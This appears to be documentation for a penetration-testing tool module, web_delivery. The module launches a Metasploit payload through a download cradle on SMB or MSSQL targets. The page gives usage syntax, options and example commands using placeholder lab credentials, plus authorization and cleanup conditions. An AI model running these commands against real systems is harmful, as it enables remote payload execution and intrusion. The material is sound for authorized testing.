# web_delivery

> **Status — Classified compatibility module:** Route: provider-compatible. No independent live result retained.

## Synopsis

Kicks off a Metasploit Payload using the exploit/multi/script/web_delivery module

## What it does

`web_delivery` is an installed NetExec compatibility module described by its official source as: Kicks off a Metasploit Payload using the exploit/multi/script/web_delivery module. Its declared protocol surface is smb, mssql, and Killshot classifies its implementation route as `provider-compatible`.

## Why and when to use it

Use `web_delivery` when that source-defined capability is the authorized objective and a stock module is preferable to recreating its protocol behavior. The `provider-compatible` classification tells the operator whether Killshot can supply the connection objects and hooks the module actually uses.

## Prerequisites and permissions

Supply working smb, mssql authentication, satisfy the product/role/OS conditions stated by the module, and configure its source-declared options (beginning with: URL  URL for the download cradle). The installed metadata reports `requires_admin=not declared`; an undeclared value is not a promise that low privilege is sufficient.

## Successful output and artifacts

Successful `web_delivery` output is the module-specific result implied by “Kicks off a Metasploit Payload using the exploit/multi/script/web_delivery module”, emitted through its declared hooks (`ps_execute`) and native operations (`module-defined`). Killshot does not turn a zero exit code into fabricated evidence; retained output must contain that meaningful result.

## Usage

```text
killshot smb TARGET -u USER [-p '[REDACTED]'|-H NTLM_HASH|-k] -M web_delivery [-o NAME=VALUE ...]
```

## Supported Protocols

smb, mssql

## Actions

`execute`

| Property | Value |
|---|---|
| Killshot route | `provider-compatible` |
| Supported protocols from installed source | `smb, mssql` |
| Generic execution hooks | `ps_execute` |
| Native connection operations | `module-defined` |
| Requires admin | `not declared` |
| Upstream opsec-safe declaration | `not declared` |
| Installed source | `/usr/lib/python3/dist-packages/nxc/modules/web_delivery.py` |

## Module Options

```text
URL  URL for the download cradle
PAYLOAD  Payload architecture (choices: 64 or 32) Default: 64
```

## Enumerate before running

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-shares execute
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-dir execute --set share=SYSVOL --set folder=.
```

Module check: correlate `web_delivery` prerequisites with its documented target, privilege, service, and artifact requirements.

**Positive evidence:** authorized write access, callback routing, listener reachability, and cleanup ownership are validated. Positive output must identify the intended target and authorized identity, not merely show that port 445 responds.

**Stop conditions:** Do not run `web_delivery` when its documented prerequisite evidence is absent. Also do not run when write access or callback routing is unproven, the listener is not controlled, or cleanup cannot be guaranteed.

## Examples

## Runnable compatibility command

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M web_delivery -o URL=audit-url
```

```bash
killshot mssql 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M web_delivery -o URL=audit-url
```

## Evidence

- No module-named retained evidence file was found.

## Routing rule

Native LDAP, SMB, MSSQL, WMI, registry, share, coercion, and connection-object operations remain on the native protocol path. Provider-compatible hooks may use Killshot's execution boundary. A mixed module retains both behaviors.

## Prerequisites and cleanup

Read the module's installed option help before execution. Product-, role-, hardware-, OS-, or vulnerability-specific prerequisites remain mandatory. Mutating modules require a reversible authorized-lab plan; a zero exit code without the module's meaningful result is not a pass.
